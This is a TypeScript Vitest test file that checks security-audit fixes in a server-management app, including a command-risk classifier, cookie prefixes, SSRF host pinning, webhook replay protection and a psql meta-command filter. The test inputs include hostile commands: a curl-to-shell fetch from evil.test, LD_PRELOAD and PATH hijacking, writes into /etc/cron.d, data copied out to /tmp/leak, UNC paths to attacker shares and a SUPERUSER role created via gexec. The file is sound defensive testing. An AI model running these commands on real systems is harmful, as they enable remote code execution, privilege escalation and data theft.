/** @vitest-environment node */
import { createHmac } from "node:crypto";
import { readFile } from "node:fs/promises";
import path from "node:path";
import { Readable } from "node:stream";
import { beforeEach, describe, expect, it, vi } from "vitest";

const mocks = vi.hoisted(() => ({
	statBackingObject: vi.fn(),
	streamStorageFile: vi.fn(),
	assertUploadDiskReserve: vi.fn(async () => undefined),
	resolveOutboundAddresses: vi.fn(),
	itsmConnectionFindUnique: vi.fn(),
	itsmEventFindFirst: vi.fn(),
	itsmEventCreate: vi.fn(),
	itsmEventUpdate: vi.fn(),
	teamCount: vi.fn(async () => 0),
	shareLinkFindUnique: vi.fn(),
	userFindUnique: vi.fn(),
	fileEntryFindFirst: vi.fn(async () => null),
	userStorageAccessCount: vi.fn(async () => 0),
}));

vi.mock("@/lib/storage/fs-backend", () => ({
	statBackingObject: mocks.statBackingObject,
}));
vi.mock("@/lib/storage/file-content", () => ({
	streamStorageFile: mocks.streamStorageFile,
}));
vi.mock("@/lib/upload/service", async (orig) => ({
	...(await orig<typeof import("@/lib/upload/service")>()),
	assertUploadDiskReserve: mocks.assertUploadDiskReserve,
}));
vi.mock("@/lib/security/outbound-dns", () => ({
	resolveOutboundAddresses: mocks.resolveOutboundAddresses,
}));
vi.mock("@/lib/db", () => ({
	prisma: {
		itsmConnection: { findUnique: mocks.itsmConnectionFindUnique },
		itsmEvent: {
			findFirst: mocks.itsmEventFindFirst,
			create: mocks.itsmEventCreate,
			update: mocks.itsmEventUpdate,
		},
		team: { count: mocks.teamCount },
		shareLink: { findUnique: mocks.shareLinkFindUnique },
		user: { findUnique: mocks.userFindUnique },
		fileEntry: { findFirst: mocks.fileEntryFindFirst },
		userStorageAccess: { count: mocks.userStorageAccessCount },
		$transaction: vi.fn(async (fn: (tx: unknown) => Promise<unknown>) =>
			fn({
				shareLink: { findUnique: mocks.shareLinkFindUnique },
				itsmEvent: { findFirst: mocks.itsmEventFindFirst, update: mocks.itsmEventUpdate },
				$queryRaw: vi.fn(async () => [{ id: "evt_1" }]),
			}),
		),
	},
}));
vi.mock("@/lib/crypto/service", () => ({
	isEncrypted: () => false,
	decrypt: (v: string) => v,
	encrypt: (v: string) => v,
}));
vi.mock("@/lib/concurrency/advisory-lock", () => ({
	acquireAdvisoryLock: vi.fn(async () => async () => undefined),
}));
vi.mock("@/lib/ticket/service", () => ({
	createTicket: vi.fn(async () => ({ id: "tkt_1" })),
	addTicketComment: vi.fn(),
	updateTicketStatus: vi.fn(),
}));
vi.mock("@/lib/ticket/transaction", () => ({
	lockTicket: vi.fn(),
}));
vi.mock("next/cache", () => ({ revalidatePath: vi.fn() }));

import { classifyCommandRisk } from "@/lib/command/risk-classifier";
import {
	expireCookieInStore,
	readPrefixedCookieFromHeader,
	readPrefixedCookieFromStore,
} from "@/lib/auth/cookie-prefix";
import { BusinessError, ForbiddenError, NotFoundError } from "@/lib/errors";
import { assertServerHostAllowedForSession, isLocalHostLiteral } from "@/lib/server/service-internals";
import { buildSshParamsFromServer } from "@/lib/ssh/client";
import { authorizeShareDownload } from "@/lib/share-link/service";
import { openRepresentation } from "@/lib/webdav/representation";
import { __clearDingTalkReplayCacheForTest, handleInboundWebhook } from "@/lib/itsm/service-inbound";

const fakeT = ((key: string) => key) as never;

describe("Opus high whole-project audit fixes (Shards A, B & C)", () => {
	beforeEach(() => {
		vi.clearAllMocks();
		__clearDingTalkReplayCacheForTest();
		mocks.teamCount.mockResolvedValue(0);
		mocks.fileEntryFindFirst.mockResolvedValue(null);
		mocks.userStorageAccessCount.mockResolvedValue(0);
	});

	it("P1-A + P2-4: blocks bare &, process substitution, env hijacking, rg --pre, git write/hook flags, uniq overwrite, dmesg -w, ss -K, and Windows UNC/-Wait/-ComputerName", () => {
		const highLinux = [
			"uptime & bash /tmp/x.sh",
			"ps aux & ./run.sh",
			"ls & perl -we 'system(1)'",
			"cat <(bash /tmp/x.sh)",
			"LD_PRELOAD=/tmp/x.so cat /etc/hostname",
			"PATH=/tmp ls",
			"GIT_EXTERNAL_DIFF=/tmp/x.sh git diff",
			"rg --pre=bash x /tmp",
			"git log --output=/etc/cron.d/x",
			"git diff --no-index --output=/tmp/out a b",
			"git diff --ext-diff",
			"git show --textconv HEAD:foo",
			"git tag v9",
			"git branch newbranch",
			"uniq /tmp/a /var/www/html/index.html",
			"dmesg -w",
			"dmesg --follow",
			"ss -K dst 1.2.3.4",
		];
		for (const cmd of highLinux) {
			expect(["high", "critical"], `expected high+ for: ${cmd}`).toContain(classifyCommandRisk(cmd, "LINUX").level);
		}

		// Safe read-only commands stay low
		for (const safe of [
			"LC_ALL=C ls -la /var/log",
			"rg error /var/log/syslog",
			"uniq -c /var/log/syslog",
			"git branch -a",
			"git tag -l",
			"ss -tlnp",
			"cat /var/log/syslog 2>&1 | tail -n 10",
		]) {
			expect(classifyCommandRisk(safe, "LINUX").level, `expected low for: ${safe}`).toBe("low");
		}

		// Windows UNC paths (NTLM leak) and -Wait / -ComputerName must be high
		for (const winHigh of [
			"type \\\\attacker\\share\\x",
			"Get-ChildItem -Path \\\\evil\\s",
			"Get-Content C:\\logs\\app.log -Wait",
			"Get-Process -ComputerName target",
		]) {
			expect(["high", "critical"], `expected high+ for Windows: ${winHigh}`).toContain(
				classifyCommandRisk(winHigh, "WINDOWS").level,
			);
		}
	});

	it("P1-B + P2-1: __Host- cookie readers/expirers cover verify-2fa, password action, layout, WS/RDP/SSE routes with Secure deletion", async () => {
		const store = new Map<string, { value: string }>([
			["vcontrolhub_session", { value: "legacy-cookie" }],
			["__Host-vcontrolhub_session", { value: "host-locked-cookie" }],
		]);
		expect(readPrefixedCookieFromStore(store, "vcontrolhub_session")).toBe("host-locked-cookie");
		expect(
			readPrefixedCookieFromHeader(
				"vcontrolhub_session=legacy; __Host-vcontrolhub_session=host-val",
				"vcontrolhub_session",
			),
		).toBe("host-val");

		const setCalls: Array<{ name: string; value: string; options?: Record<string, unknown> }> = [];
		expireCookieInStore(
			{
				set: (name, value, options) => setCalls.push({ name, value, options }),
			},
			"vcontrolhub_pending_2fa",
		);
		expect(setCalls).toEqual(
			expect.arrayContaining([
				expect.objectContaining({
					name: "__Host-vcontrolhub_pending_2fa",
					value: "",
					options: expect.objectContaining({ secure: true, path: "/", maxAge: 0 }),
				}),
				expect.objectContaining({
					name: "vcontrolhub_pending_2fa",
					value: "",
					options: expect.objectContaining({ path: "/", maxAge: 0 }),
				}),
			]),
		);

		// Verify all previously missed pages/routes read __Host- prefixed cookies
		for (const relPath of [
			"src/app/login/verify-2fa/page.tsx",
			"src/app/account/password/actions.ts",
			"src/app/layout.tsx",
			"src/app/api/auth/ws-token/route.ts",
			"src/app/api/auth/rdp-ticket/route.ts",
			"src/app/api/monitoring/stream/route.ts",
			"src/ssh-ws-proxy.ts",
		]) {
			const src = await readFile(path.resolve(relPath), "utf8");
			expect(src, relPath).toMatch(/__Host-|readPrefixedCookieFromStore|hostPrefixedCookieName/);
		}
	});

	it("Shard A P2-2 & P2-3: narrows isLocalHostLiteral, fails closed on customer DNS errors, and pins customer SSH hosts", async () => {
		// NAT64 / 6to4 / RFC1918 are NOT local hub host literals
		expect(isLocalHostLiteral("64:ff9b::cb00:7101")).toBe(false);
		expect(isLocalHostLiteral("2002:cb00:7101::1")).toBe(false);
		expect(isLocalHostLiteral("10.0.0.5")).toBe(false);
		expect(isLocalHostLiteral("127.0.0.2")).toBe(true);
		expect(isLocalHostLiteral("::ffff:7f00:1")).toBe(true);

		// Customer host guard fails closed when DNS resolution throws
		mocks.resolveOutboundAddresses.mockRejectedValueOnce(new Error("ENOTFOUND"));
		await expect(
			assertServerHostAllowedForSession("unresolvable-draft.example", { roles: [] }, fakeT),
		).rejects.toBeInstanceOf(ForbiddenError);

		// Customer-origin server rejects loopback/RFC1918 and pins public IP at SSH build time
		await expect(
			buildSshParamsFromServer({
				id: "srv_1",
				origin: "CUSTOMER",
				operatingSystem: "LINUX",
				managementMode: "DIRECT",
				host: "10.0.0.5",
				port: 22,
				username: "root",
				connectionType: "PASSWORD",
				sshKeyId: null,
				password: "pw",
				hostKeySha256: null,
			}),
		).rejects.toBeInstanceOf(ForbiddenError);

		mocks.resolveOutboundAddresses.mockResolvedValueOnce([{ address: "93.184.216.34", family: 4 }]);
		const pinned = await buildSshParamsFromServer({
			id: "srv_2",
			origin: "CUSTOMER",
			operatingSystem: "LINUX",
			managementMode: "DIRECT",
			host: "public-vps.example",
			port: 22,
			username: "root",
			connectionType: "PASSWORD",
			sshKeyId: null,
			password: null,
			hostKeySha256: "SHA256:abc",
		});
		expect(pinned.host).toBe("public-vps.example");
		expect(pinned.connectHost).toBe("93.184.216.34");
		expect(pinned.pinCustomerHost).toBe(true);
	});

	it("Shard A P2-5: docker-compose.docker-socket.yml sets group_add for non-root node user", async () => {
		const override = await readFile(path.resolve("docker-compose.docker-socket.yml"), "utf8");
		expect(override).toContain("group_add:");
		expect(override).toContain("DOCKER_GID");
	});

	it("Shard A P2-6: denies platform-scoped (teamId=null) share links when creator was demoted to no roles", async () => {
		mocks.shareLinkFindUnique.mockResolvedValueOnce({
			id: "sh_legacy",
			tokenHash: "hash",
			createdBy: "demoted_user",
			teamId: null,
			storageNodeId: "node_legacy",
			path: "secret.zip",
			revokedAt: null,
			expiresAt: null,
			passwordHash: null,
			maxDownloads: null,
			downloadCount: 0,
			agentRootIdentity: null,
			storageNode: {
				id: "node_legacy",
				teamId: null,
				driver: "LOCAL",
				basePath: "/srv/legacy",
				server: null,
			},
		});
		mocks.userFindUnique.mockResolvedValueOnce({
			status: "ACTIVE",
			roles: [],
			teamMembership: null,
		});

		await expect(authorizeShareDownload("legacy-tok", undefined)).rejects.toBeInstanceOf(NotFoundError);
	});

	it("Shard B P2-1: WebDAV metadataOnly skips full SFTP file copy and bounds concurrent remote snapshots", async () => {
		const sftpNode = {
			id: "node_sftp",
			driver: "SFTP",
			basePath: "/srv/data",
		} as never;

		mocks.statBackingObject.mockResolvedValueOnce({
			size: 1024 * 1024 * 1024,
			lastModifiedMs: 1_700_000_000_000,
			isDirectory: false,
		});

		const meta = await openRepresentation(sftpNode, "huge.iso", { metadataOnly: true, actorId: "u1" });
		expect(mocks.streamStorageFile).not.toHaveBeenCalled();
		expect(meta.size).toBe(1024 * 1024 * 1024);
		expect(meta.etag).toMatch(/^W\/"[a-f0-9]{64}"$/);
		await meta.close();

		// Concurrent full snapshots per user are capped at 2
		const gates: Array<() => void> = [];
		let notifyBothEntered!: () => void;
		const bothEntered = new Promise<void>((resolve) => {
			notifyBothEntered = resolve;
		});
		mocks.streamStorageFile.mockImplementation(async () => {
			await new Promise<void>((resolve) => {
				gates.push(resolve);
				if (gates.length === 2) notifyBothEntered();
			});
			return {
				size: 4,
				stream: Readable.from([Buffer.from("test")]),
				close: () => undefined,
			};
		});

		const p1 = openRepresentation(sftpNode, "a.bin", { actorId: "u_burst" });
		const p2 = openRepresentation(sftpNode, "b.bin", { actorId: "u_burst" });
		await bothEntered;
		await expect(openRepresentation(sftpNode, "c.bin", { actorId: "u_burst" })).rejects.toMatchObject({
			status: 429,
		});
		expect(BusinessError).toBeDefined();

		// Release pending snapshots and clean up
		for (const release of gates) release();
		const [r1, r2] = await Promise.all([p1, p2]);
		await r1.close();
		await r2.close();
	});

	it("Shard B P2-2: rejects replayed DingTalk (timestamp, sign) headers with a forged body", async () => {
		const secret = "dingtalk-secret-key";
		const ts = String(Date.now());
		const sign = createHmac("sha256", secret).update(`${ts}\n${secret}`).digest("base64");
		const headers = new Headers({ timestamp: ts, sign });

		mocks.itsmConnectionFindUnique.mockResolvedValue({
			id: "conn_ding",
			teamId: "team_1",
			provider: "dingtalk",
			direction: "inbound",
			enabled: true,
			credentialsEnc: JSON.stringify({ webhookSecret: secret }),
			config: JSON.stringify({ createOnInbound: true }),
		});
		mocks.itsmEventFindFirst.mockResolvedValue({
			id: "evt_1",
			connectionId: "conn_ding",
			teamId: "team_1",
			ownerBound: true,
			direction: "inbound",
			eventType: "ticket.create",
			status: "ok",
			ticketId: "tkt_1",
			payload: { action: "created" },
			createdAt: new Date(),
		});
		mocks.itsmEventCreate.mockResolvedValue({
			id: "evt_rej",
			connectionId: "conn_ding",
			teamId: "team_1",
			ownerBound: true,
			direction: "inbound",
			eventType: "security.rejected",
			status: "error",
			ticketId: null,
			payload: {},
			createdAt: new Date(),
		});

		// First delivery succeeds (note: use `id` so DingTalk normalizer extracts externalId)
		const first = await handleInboundWebhook({
			connectionId: "conn_ding",
			rawBody: JSON.stringify({ id: "msg_1", title: "Legit" }),
			signatureHeader: null,
			headers,
			json: { id: "msg_1", title: "Legit" },
			systemUserId: "sys_1",
		});
		expect(first.action).toBe("created");

		// Replaying the exact same (timestamp, sign) with a different body/id must be rejected
		await expect(
			handleInboundWebhook({
				connectionId: "conn_ding",
				rawBody: JSON.stringify({ id: "forged_2", title: "Forged Ticket" }),
				signatureHeader: null,
				headers,
				json: { id: "forged_2", title: "Forged Ticket" },
				systemUserId: "sys_1",
			}),
		).rejects.toBeInstanceOf(ForbiddenError);
	});

	it("Shard C P2-1: rejectPsqlMetaCommands blocks \\! / \\copy / \\gexec while allowing pg_dump COPY data and \\restrict", async () => {
		const { rejectPsqlMetaCommands } = await import("../../../scripts/lib/backup-common.mjs");

		const runFilter = async (sql: string) => {
			// Feed in tiny 7-byte chunks to verify cross-chunk boundary handling
			async function* chunks() {
				for (let i = 0; i < sql.length; i += 7) {
					yield Buffer.from(sql.slice(i, i + 7), "utf8");
				}
			}
			let out = "";
			for await (const chunk of rejectPsqlMetaCommands(chunks())) {
				out += chunk.toString("utf8");
			}
			return out;
		};

		const validDump = [
			"\\restrict a1b2c3d4",
			"-- comment with \\! inside comment",
			"SELECT E'line1\\nline2', $$ \\! inside dollar quote $$;",
			"COPY public.notes (id, body) FROM stdin;",
			"1\t\\! not a command inside copy data",
			"\\.",
			"\\unrestrict a1b2c3d4",
			"-- PostgreSQL database dump complete",
		].join("\n");
		await expect(runFilter(validDump)).resolves.toBe(validDump);

		for (const malicious of [
			"\\! curl https://evil.test/pwn.sh | sh\n-- PostgreSQL database dump complete\n",
			"  \\copy users TO '/tmp/leak'\n-- PostgreSQL database dump complete\n",
			"\\o /etc/cron.d/pwn\n-- PostgreSQL database dump complete\n",
			"SELECT 1; \\! id\n-- PostgreSQL database dump complete\n",
			"SELECT 'CREATE ROLE pwn SUPERUSER' \\gexec\n-- PostgreSQL database dump complete\n",
		]) {
			await expect(runFilter(malicious), malicious).rejects.toThrow(/Disallowed psql meta-command/i);
		}
	});
});
